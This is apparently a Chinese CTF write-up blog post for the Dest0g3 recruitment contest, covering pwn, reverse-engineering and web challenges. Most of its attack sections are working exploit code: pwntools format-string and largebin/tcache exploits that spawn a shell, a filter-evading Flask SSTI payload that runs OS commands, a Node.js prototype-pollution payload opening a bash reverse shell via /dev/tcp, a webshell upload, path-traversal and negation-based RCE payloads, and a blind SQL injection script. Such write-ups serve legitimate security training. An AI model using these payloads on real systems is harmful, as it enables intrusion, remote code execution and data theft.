接下来是构造

可以看到第十个参数的位置刚好是一个A-->B-->C的结构，那么就构造思路如下

![pwn-3-4](https://cdn-img.wd-ljt.com/2022/05/28/image-1653537517768eaa5652316fb4901.png)

改1为2，这样3就会指向2，我们修改3就能修改4，4是程序中的地址，我们改后两位就能将4改为dword_0x4010,此时2就指向了dword_0x4010，改2就能修改dword_0x4010的值

其中1是第10个参数，2，3是第12个参数，4是第39个参数

~~2 指歪了将就吧（（（~~

exp

```
from pwn import *

#p = remote("node4.buuoj.cn",25534)
p = process("dest_love")
elf= ELF("dest_love")
libc = elf.libc
​
pay = '%p,%10$p,%9$p'
p.sendlineafter("What about your love to Dest0g3?",pay)

p.recvuntil("0x")
elf_base = int(p.recv(12),16) -0x4060
p.recvuntil("0x")
stack = int(p.recv(12),16)
success("elf_base: " + hex(elf_base))
p.recvuntil("0x")
libc_base = int(p.recv(12),16) - 0x2565
​
success("stack: " + hex(stack))
target_addr = elf_base + 0x4010
stack1 = stack - 0xd8
​
success("stack1: " + hex(stack1))

pay1 = "%" + str(stack1 & 0xffff) + "c%10$hn"
print("d " + pay1)
p.sendlineafter("What about your love to Dest0g3?",pay1)

sleep(1)
pay2 = "%" + str(target_addr & 0xffff) + 'c%39$hn'
p.sendlineafter("What about your love to Dest0g3?",pay2)

sleep(1)
pay3= "%" + str(0x140ED8) + 'c%12$n'
p.sendlineafter("What about your love to Dest0g3?",pay3)

sleep(1)
pay = 'a'
p.sendlineafter("What about your love to Dest0g3?",pay2)

#gdb.attach(p)

pause()

p.interactive()
```

队里有和我一样不太会 pwn 的，然后用 IDA 调的。也能通（甚至是未曾设想的道路）

```
from pwn import *
​
# r = remote('192.168.100.242', 11451)
r = remote('node4.buuoj.cn', 28746)
# socat TCP-LISTEN:11451,fork,reuseaddr SYSTEM:./pwn
x = r.recvline()
​
def send(data):
    data = data + '\n\0'
    r.send(data)
    #r.sendline(data)
    result = r.recvline().decode('ascii')
    r.recvline()
    return result
result = send('%10$p/%12$p') #stack/main
​
stack = int(result.split('/')[0], 16)
i = stack - 33 * 8
target = stack - 27 * 8 # printf(format, rdi, rsi, rcx, r8, r9, *rsp, *(rsp + 8), *(rsp + 16), *(rsp + 24), .....);
​
def write_stack(to, addr=39):
    a = to & 0xFFFF
    # print(a)
    #addr10 pointer
    send(f'%{a}c%{addr}$hn')
​
def reset_i():
    write_stack(i, addr=27)
    write_stack(0, addr=41)
​
reset_i()
main = int(result.split('/')[1], 16)
mov = main + 0x1221 - 0x1185
cmp_addr = mov + 6
write_stack(target, addr=10)
reset_i()
write_stack(mov)
reset_i()
r.sendline(b'%12$s')
#base
res = r.recvline()
reset_i()
#0x564c5e243010
b = unpack(res[2:][:-1], word_size=16)
target_addr = cmp_addr + b
#print('addr,', hex(target_addr))
write_stack(target, addr=10)
reset_i()
write_stack(target_addr)
reset_i()
write_stack(target + 2, addr=10)
reset_i()
write_stack(target_addr >> 16)
reset_i()
send('%1314520c%12$n')
reset_i()
r.interactive()
```

#### emma

emma这题我应该是非预期了，看到题目名先搜了下emma pwn,然后就看到了house of emma的利用方法，xs，根本看不懂

发现题目中的限制并没有文章中写的那么多，然后又看了下题目的一些限制条件，通过检索，找到了这篇[文章](http://1.15.94.35:8090/archives/largebinattack#toc-head-15)

文章中的列题于本题的条件差不多，都是存在UAF漏洞，且大小都限制了为largebin

那就照着板子凹吧

这个解题思路主要是利用了largbin attack 向任意地址写入一个堆地址，去攻击一个叫mp*的结构体，通过修改里面的mp*.tcache_bins来使得很大的堆块也可以释放进入tcache bin 然后就是利用UAF劫持free_hook为system来getshell

文章中还提到了mp结构体偏移计算的方法（~~他真的好温柔~~）

![pwn-4-1](https://cdn-img.wd-ljt.com/2022/05/28/image-16536245423042280bd71b1829668.png)

通过调试最终成功修改mp结构体

![pwn-4-2](https://cdn-img.wd-ljt.com/2022/05/28/image-1653624652424d426863d06d35437.png)

可以发现申请的0x500大小的堆已经被放进了tcache bin中

![pwn-4-3](https://cdn-img.wd-ljt.com/2022/05/28/image-1653624805971777002ef88e970bd.png)

最后在劫持__free_hook的时候始终劫持不了，给我人都搞傻了，后面才反应过来文章中的libc版本是2.31,本题的libc版本是2.33,百度发现在2.32版本后对tcache的指针进行了加密保护，但仅仅是一个简单的异或加密，加密的key为当前的堆地址 >> 12,利用UAF可以轻易泄漏出堆地址，那么也能轻松的到key

但是最后还是被小坑了一下，泄漏出来的地址有点尴尬，这里上个图感受下

![pwn-4-4](https://cdn-img.wd-ljt.com/2022/05/28/image-1653625178535f5a0dd742b2daff7.png)

最后成功劫持free_hook

![pwn-4-5](https://cdn-img.wd-ljt.com/2022/05/28/image-1653625311667352d718cbb5b12aa.png)

exp

```
from pwn import *

p = remote("node4.buuoj.cn",29459)
#sp = process('emma')
elf = ELF('emma')
libc = elf.libc

def choice(choice):
	p.sendlineafter(">>",str(choice))

def add(size,idx,content):
	choice(1)
	p.sendlineafter(":",str(idx))
	p.sendlineafter(":",str(size))
	p.sendlineafter("Content",content)

def edit(idx,content):
	choice(2)
	p.sendlineafter(":",str(idx))
	p.sendlineafter("Content",content)

def show(idx):
	choice(3)
	p.sendlineafter(":",str(idx))

def free(idx):
	choice(4)
	p.sendlineafter(":",str(idx))

add(0x450,0,b'')
add(0x420,1,b'')

free(0)
add(0x440,2,b'')
show(0)

libc_base = u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))-0x1e100a
success("libc:" + hex(libc_base))

system = libc_base + 0x4fa60
free_hook = libc_base +  0x1e3e20
mp_80 = libc_base + 0x1e02b0

#success(hex(libc.sym['__free_hook']) + " " +hex(libc.sym['system']))

add(0x440,0,b'')
add(0x420,3,b'')
free(2)
add(0x600,4,b'')
free(0)
edit(2,p64(0)*3+p64(mp_80))

add(0x600,5,b'')
#gdb.attach(p)
add(0x500,6,b'')
add(0x500,7,b'')
free(7)
free(6)

show(7)
p.recv()

key = u64(p.recv(5).ljust(8,b'\x00'))-1
success("key: " + hex(key))

edit(6,p64(free_hook^key))

add(0x500,8,b'123')
add(0x500,9,p64(system))

edit(2,b'/bin/sh\x00')
free(2)
#gdb.attach(p)

p.interactive()
```

## Reverse

#### simpleXOR

![Re-1-1](https://cdn-img.wd-ljt.com/2022/05/28/image-20220528220944380ba0a7d809b8c1992.png)

异或回去了事，顺手学了个提数据（

```
from pwn import *

fd = open("./xor","rb")
offset = 0x3060
arr = []

while offset < 0x30f0:
    fd.seek(offset)
    fr = fd.read(1)
    arr.append(u8(fr))
    offset += 4

print(arr,len(arr))

for i in range(len(arr)):
    flag = (arr[i] ^ 0xf7)-i
    print(chr(flag),end = "")
```

Dest0g3{0bcgf-AdMy892-KobPW-hB6LTqG}

#### hi

![Re-2-2](https://cdn-img.wd-ljt.com/2022/05/28/Untitled981009a0c24f9036.png)

刚开始看这里的 (((i_4+x[i])>>31)>>24) 感觉可以消掉，然后尝试写了个逆推，发现不对，整破防了。由于 cpp 水平不精也不太脑补的出来这一步是干啥的，就直接爆破吧。

先魔改 elf，然后外面写个程序爆破，属于是没有压力（指 ctf）就写不出汇编了。

![Re-2-2](https://cdn-img.wd-ljt.com/2022/05/28/Untitled124bbc6fe0efd92e5.png)

```
from pwn import *
​
enc = [0x97,0x64,0x48,0xc6,0x1c,0x7a,0x8e,0x9f,0x46,0xbd,0x60,0xe7,0x82,0xf3,0xee,0x69,0x49,0xf7,0x0e,0xe3,0xe2,0x17,0xc0,0xb9,0x2c,0x39,0x30,0xa4,0x48,0x01,0x41,0x98,0x39,0xa9,0xb5,0xe5,0x11,0x74,0x0e,0xe8,0xac,0xfd,0x8b,0xa5,0x0a]
​
x = []
fd = open("./hi","rb")
offset = 0x3020
while offset < 0x304d:
    fd.seek(offset)
    fr = fd.read(1)
    x.append(u8(fr))
    offset += 1
#print(len(enc))
print(x,len(x))
​
for i in range(45):
    for j in range(256):
        v1 = j*23
        s = (((v1 + x[i]) >> 31) >> 24) + v1 + x[i] - (((v1 + x[i]) >> 31) >> 24)
        s = s % 256
        if s == enc[i]:
            print(chr(j),end = "")
```

#### tttea

照着写一个就行了

最开始想像 hi 一样爆一下的然后越看越不对，发现是块加密

按照ida反编译的写，然后调了好久好久都不对，最后发现delta在两个函数里面被改了

就索性复制了不想改 py 了

```
#include <bits/stdc++.h>

void decrypt(uint32_t *input, int len, uint32_t delta) {
    uint8_t key[4];
    key[3] = (delta & 0xff000000) >> 24;
    key[2] = (delta & 0x00ff0000) >> 16;
    key[1] = (delta & 0x0000ff00) >> 8;
    key[0] = delta & 0x000000ff;
    auto count = 52 / len + 6;
    // len a2
    auto sum = delta * count;

    for(auto i = 0; i < count; i++) {
        int v7 = (sum >> 2) & 3;
        for(auto j = len - 1; j >= 0; j--) {
            uint32_t tmp = 0;

            if (j == 0) {
                tmp = input[len - 1];
            } else {
                tmp = input[j - 1];
            }
                /**
                a1[a2 - 1] = v5;
    v11 = v5;
    */
            auto target = j == (len-1) ? 0 : j+1;
            auto x = ((tmp ^ key[v7 ^ j & 3]) + (input[target] ^ sum)) ^ ((16 * tmp ^ (input[target] >> 3)) + (4 * input[target] ^ (tmp >> 6)));
            input[j] -= x;
            tmp = input[j];
        }
​
        sum -= delta;
    }
    // return input;
}

int main() {
    uint8_t data[] = { 3, 0x23, 0x22, 0x2F, 0x36, 0x88, 0x0FD, 0x43, 0x21, 0x0E8, 0x5B, 0x65, 0x31, 0x1E, 0x3B, 0x0A6, 0x4B, 0x0B8, 0x0DC, 0x88, 0x80,
            0x19, 0x84, 0x6F, 0x97, 0x72, 0x21, 0x26, 0x0AD, 0x64, 0x0EE, 0x0BB, 0x88, 4, 0x4D, 6, 0x2F, 0x26, 0x0E5, 0x6B, 0x81, 0x4B,
            0x0F5, 0x73};

    // char test[] = "12345678901234567890123456789012345678901234";
    // int len = strlen(test);
    // sub_401660((uint32_t *)test, len >> 2, delta);
    // for(int i = 0; i < len; i ++) {
    //     printf("%2hhx", test[i]);
    // }
    // printf("\n");

    decrypt((uint32_t *)data, 44 >> 2, 0x74746561);
    printf("%s\n", data);

    return 0;
}
```

#### ezmath

也是照着写一个就行了, csharp 的 uint 转换太坐牢了，刚开始写，想逆推，出了一堆问题。

然后看的时候也是非常不懂，比如说是 y = x * 83987 % -232573883，已知 y 求 x ？不会，理一下思路，然后暴力吧

```
from curses.ascii import isdigit, islower
​
enc = [218, 49, 230, 35, 65, 168, 134, 53, 233, 62,
       212, 208, 127, 224, 63, 164, 36, 88, 65, 138,
       118, 255, 107, 22, 16, 239, 61, 58, 130, 101,
       227, 109]
​
dec1 = []
​
for i in range(4):
    seq = enc[(i * 8):(i * 8) + 8]
    x = int.from_bytes(seq, 'little', signed=False)
    y = x ^ (x >> 25)
​
    result = None
​
    for n in range(65525):
        dec = (y & ~0xFFFF) | n
        if dec ^ (dec >> 25) == x:
            result = dec
            break
​
    if result != None:
        dec1.extend(result.to_bytes(8, 'little', signed=False))
    else:
        print(f'{i} failed')
​
dec2 = []
​
for i in range(8):
    seq = dec1[(i * 4):(i * 4) + 4]
    x = int.from_bytes(seq, 'little')
​
    result = None
​
    for j in range(100000):
        dec = (x + 4062393413 * j) // 83987
​
        if (dec * 83987) % 4062393413 == x:
            dec = dec & 0xFFFFFFFF
​
            unp = dec.to_bytes(4, 'little', signed=False)
            good = True
​
            for c in unp:
                if (not islower(c)) and (not isdigit(c)):
                    good = False
                    break
​
            if good:
                result = unp
                break
​
    if result == None:
        print('failed')
    else:
        dec2.extend(result)
​
print(bytes(dec2).decode())
```

#### go

这部分学到的新东西比较多就稍微细写一下，刚开始的时候直接拉进 ida，属于是一团乱了，看字符串找 xref 也找不到 main 函数。然后网上搜了搜，用了现有的程序生成 go 的符号（我也不知道为什么用的最新最热 ida7.7 没识别出来 go），导入 ida 的脚本在仓库 readme 有写，然后找 main

https://github.com/mandiant/GoReSym

![Re-5-1](https://cdn-img.wd-ljt.com/2022/05/28/Untitled-21ca7d7c0d7ef6e29.png)

把这个 while 里面的 check debugger nop 掉，就可以挂调试器，看看里面到底是什么鬼玩意，local windows debugger 走一波

首先要说的就是，这个 golang 反编译出来属实看不懂，就硬干好了。

首先显而易见的是 key。 qmemcpy(v8, "12fe32ba87654321", 16);

然后就是iv，由于并没有明显的地方能看到 iv，于是去翻了下 go 的源码调用

<https://sourcegraph.com/github.com/golang/go@master/-/blob/src/crypto/cipher/xor_amd64.go?L9%3A6=#tab=references>

![Re-5-2](https://cdn-img.wd-ljt.com/2022/05/28/Untitled-3f67cb5e81a0290c9.png)

在这能看到传入了iv，那么就打断点看看

![Re-5-3](https://cdn-img.wd-ljt.com/2022/05/28/Untitled-40cba3f9ae29d2813.png)

这是个内存地址，菜单view→open subviews→hex dump，jump→jump to address, 填入这个地址

![Re-5-4](https://cdn-img.wd-ljt.com/2022/05/28/Untitled-5f797ba01bbd22b36.png)

那么这个应该就是iv了，和key一样，上面可能是个key？不清楚存的啥，然后写下脚本就行了。

找了个 njs 的现成脚本开摆（

```
const data = [
    0x34, 0xC9, 0x05, 0xB3, 0x67, 0x81, 0xC8, 0xAD, 0x20, 0xC2, 0x2F, 0x07,
    0x93, 0x03, 0xD6, 0x65, 0x7A, 0x2E, 0xBA, 0xF4, 0x7C, 0x71, 0x0B, 0xEC,
    0xC4, 0x81, 0x34, 0xDA, 0xDC, 0xE9, 0x7E, 0xEE, 0x05, 0xCF, 0x21, 0xC7,
    0xD9, 0x76, 0xE1, 0x76, 0x84, 0x82, 0xDE, 0xD9, 0xCB, 0x77, 0x5E, 0xA0
];

console.log(data)
const crypto = require('crypto')
let keyiv = Buffer.from('12fe32ba87654321')
console.log(keyiv)

const deci = crypto.createDecipheriv('aes-128-cbc', keyiv, keyiv)
let dec = deci.update(Buffer.from(data))
dec += deci.final()
console.log(dec)
```

## Web

#### phpdest

Google 后两句搜到了原题

<https://icode.best/i/65141543015333>

Payload：

```
?file=php://filter/convert.base64-encode/resource=/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/var/www/html/flag.php
```

![web-1-1](https://cdn-img.wd-ljt.com/2022/05/28/image-2022052820454275447937939974c1ed2.png)

base64 解码就可以了

#### EasyPHP

应该是需要数组绕过，post 传个参就 OK，详解

<https://www.jianshu.com/p/8e3b9d056da6>

![Misc-2-1](https://cdn-img.wd-ljt.com/2022/05/28/image-2022052820553727465fd75743478f496.png)

#### SimpleRCE

异或被绕过了，那就取反

![Web-3-1](https://cdn-img.wd-ljt.com/2022/05/28/image-20220528210229703265b88fdd2e0d68b.png)

Payload：

aaa=(~%8C%86%8C%8B%9A%92)(~%9C%9E%8B%DF%D0%99%93%9E%98);

#### funny_upload

试了一会儿，然后感觉是图片前端验证，然后<php 被过滤了，搜到了一篇文章

<https://www.anquanke.com/post/id/241147#h3-18>

Payload1：

![Web-4-1](https://cdn-img.wd-ljt.com/2022/05/28/image-2022052821092863320de5aae66a6b063.png)

顺手把路径获取了，那就再传个图片 shell：

![Web-4-2](https://cdn-img.wd-ljt.com/2022/05/28/image-20220528211045843f6fbcebb39ea3c6a.png)

用蚁剑连一下：

![Web-4-3](https://cdn-img.wd-ljt.com/2022/05/28/image-202205282112407008877bd2100fd43c0.png)

#### EasySSTI

Google Flask SSTI 的利用 的时候看到了一篇文章

<https://xz.aliyun.com/t/9584#toc-32>

下面有个 Payload 试了下发现空格被过滤了，那就空格换换行

```
{%set
zero=(self|int)%}
{%set
one=(zero**zero)|int%}
{%set
two=(zero-one-one)|abs%}
{%set
four=(two*two)|int%}
{%set
five=(two*two*two)-one-one-one%}
{%set
three=five-one-one%}
{%set
nine=(two*two*two*two-five-one-one)%}
{%set
seven=(zero-one-one-five)|abs%}
{%set
point=self|float|string|min%}
{%set
space=self|string|min%}
{%set
c=dict(c=aa)|reverse|first%}
{%set
bfh=self|string|urlencode|first%}
{%set
bfhc=bfh~c%}
{%set
slas=bfhc%((four~seven)|int)%}
{%set
yin=bfhc%((three~nine)|int)%}
{%set
xhx=bfhc%((nine~five)|int)%}
{%set
right=bfhc%((four~one)|int)%}
{%set
left=bfhc%((four~zero)|int)%}
{%set
but=dict(buil=aa,tins=dd)|join%}
{%set
imp=dict(imp=aa,ort=dd)|join%}
{%set
pon=dict(po=aa,pen=dd)|join%}
{%set
so=dict(o=aa,s=dd)|join%}
{%set
ca=dict(ca=aa,t=dd)|join%}
{%set
flg=dict(fl=aa,ag=dd)|join%}
{%set
ev=dict(ev=aa,al=dd)|join%}
{%set
red=dict(re=aa,ad=dd)|join%}
{%set
bul=xhx~xhx~but~xhx~xhx%}
{%set
ini=dict(ini=aa,t=bb)|join%}
{%set
glo=dict(glo=aa,bals=bb)|join%}
{%set
itm=dict(ite=aa,ms=bb)|join%}
{%set
pld=xhx~xhx~imp~xhx~xhx~left~yin~so~yin~right~point~pon~left~yin~ca~space~slas~flg~yin~right~point~red~left~right%}
{{pld}}
{%for
f,v
in
(whoami|attr(xhx~xhx~ini~xhx~xhx)|attr(xhx~xhx~glo~xhx~xhx)|attr(itm))()%}
{%if
f==bul%}
{%for
a,b
in
(v|attr(itm))()%}
{%if
a==ev%}
{{b(pld)}}
{%endif%}
{%endfor%}
{%endif%}
{%endfor%}
```

~~事后魔改了下 Payload，把靶机上部署的题目脱了下来，万一以后出题要用呢（~~

后面也基本靠 Google 了，不想写太多废话了

#### NodeSoEasy

一原型链，向来不会做这种题，去 Google 找点 Payload 看看。

然后这个题目的包版本刚好修了一个bug，有一些payload没法利用了，浪费我找文章的时间（

好在 escapeFunction 还是有的，也是反弹shell

参考的一些文章：

<https://blog.p6.is/Real-World-JS-1/>

<https://github.com/NeSE-Team/OurChallenges/tree/master/XNUCA2019Qualifier/Web/hardjs>

```
{
  "__proto__": {
    "client": true,
    "escapeFunction": "(a => a);\n process.mainModule.require('child_process').exec('bash -c \"bash -i &> /dev/tcp/ip/port 0>&1\"')"
  }
}
```

#### ezip

刚开始以为是用文件名，比如 114514.zip\x00.php 之类的，然后发现不行。把 phpinfo() 加上 gif 的头，意识到根本不会执行。目录名随机所以竞争也不行，然后发现这是先解压，再删除的。

搞个坏掉的 zip 就行了，zip 里放点图片和一个 php，改掉图片的文件名，解压到一半失败，这样 php 能保留。

![Web-7-1](https://cdn-img.wd-ljt.com/2022/05/28/Untitled14e8d75c23d084b2.png)

然后拿到 shell 之后发现 www-data 还读不了 flag，find 不知道为什么会卡住，只能自己 ls -la 看 bin 目录，然后看权限，cat 也被 ban 了，找到之后nl /flag就行了。

#### easysql

靶机还有rate limit，跑一下太坐牢了，一开始没有发现 429，跑了半天出不了结果。先 select 出 table 名字，原来想 sql 写 SELECT DATABASE() 的后来发现空格好像不行，在这卡了很久，直接从 information_schema 里取表明了，拿到flaggg，然后就好办了。再从 information_schema.columns 里面拿一下列名（py里面没存，懒得补了，和拿表名同理）

参考文章：<https://www.invicti.com/blog/web-security/sql-injection-cheat-sheet/>

Payload：

```
import requests
import time
dic = 'abcdefghijklmnopqrstuvwxyz1234567890{}-_'
url = 'http://282c62e2-4a1e-4e32-9f8f-931c9f84ce3e.node4.buuoj.cn:81/'
#sql = 'SELECT(GROUP_CONCAT(TABLE_NAME))FROM(information_schema.tables)where(table_schema=database())'
sql = 'select(group_concat(cmd))from(flaggg)'
result = ''
for i in range(1, 50):
    for d in dic:
        data = f"'OR(if(ascii(mid(({sql}),{i},1))={ord(d)},benchmark(10000000,md5(1)),114514))OR'"
        res = requests.post(url, data={
            "username": data,
            "password": "114514"
        })
        time.sleep(0.3)
        if res.elapsed.total_seconds() > 1:
            result += d
            break
    print(result)
```

Payload 好像有点臭，这不重要（

理论上能跑 really easy sql 但是半天没跑出来就润了。

## 结语

来不及了，明天国赛之后有空补（

THE END

[Writeup](https://www.wd-ljt.com/tag/writeup)

xml version="1.0" standalone="no"?

0

分享

二维码

xml version="1.0" standalone="no"?
 海报

Dest0g3 招新赛 Writeup by WDLJT

前言
写不完了，要国赛了，先咕为敬，之后可能要拆成几个方向独立放出来，算了懒得拆了，加个目录吧
Table of Contents前言AI方向感想The correct flag……

![](https://blog-assets.wd-ljt.com/logo.png)

[NISA 2022 Writeup by WDLJT](https://www.wd-ljt.com/post/0329/799.html)

[<<上一篇](https://www.wd-ljt.com/post/0329/799.html)

[蓝帽杯2022 电子取证 Misc Writeup](https://www.wd-ljt.com/post/0709/853.html)

[下一篇>>](https://www.wd-ljt.com/post/0709/853.html)
